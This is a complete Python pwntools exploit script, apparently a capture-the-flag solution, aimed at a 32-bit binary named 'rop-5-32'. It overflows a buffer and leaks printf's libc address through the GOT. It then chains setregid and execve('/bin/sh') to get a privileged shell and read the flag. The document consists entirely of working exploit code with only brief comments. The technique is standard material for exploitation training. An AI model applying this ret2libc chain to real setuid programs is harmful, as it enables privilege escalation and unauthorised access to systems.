from pwn import *
import re

elf = ELF('./rop-5-32')
libc = ELF('/lib/i386-linux-gnu/libc.so.6')
io = elf.process()

# addresses needed to start the leak
printf_plt = elf.plt['printf']
printf_got = elf.got['printf']
input_func = elf.symbols['input_func']

# overflow buffer and call printf to find libc
payload = b"A" * 140
payload += p32(printf_plt)
payload += p32(input_func)
payload += p32(printf_got)

# find the leaked address
io.sendlineafter(b"name:", payload)
io.recvuntil(b"!")
io.recvline()
leak = u32(io.recv(4))

# calculate libc base with leaked address
printf_addr = libc.symbols['printf']
libc_base = leak - printf_addr

# calculated addresses of the actual functions
setregid = libc_base + libc.symbols['setregid']
execve = libc_base + libc.symbols['execve']
bin_sh = libc_base + next(libc.search(b"/bin/sh"))

pop2_ret = 0x080485da # gadget

# Standard payload from earlier challenges
payload2 = b"A" * 140

# setregid(50008, 50008)
payload2 += p32(setregid)
payload2 += p32(pop2_ret)
payload2 += p32(50008) + p32(50008)

# execve("/bin/sh", 0, 0)
payload2 += p32(execve)
payload2 += b"B" * 4
payload2 += p32(bin_sh)
payload2 += p32(0) + p32(0)

io.sendlineafter(b"name:", payload2)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
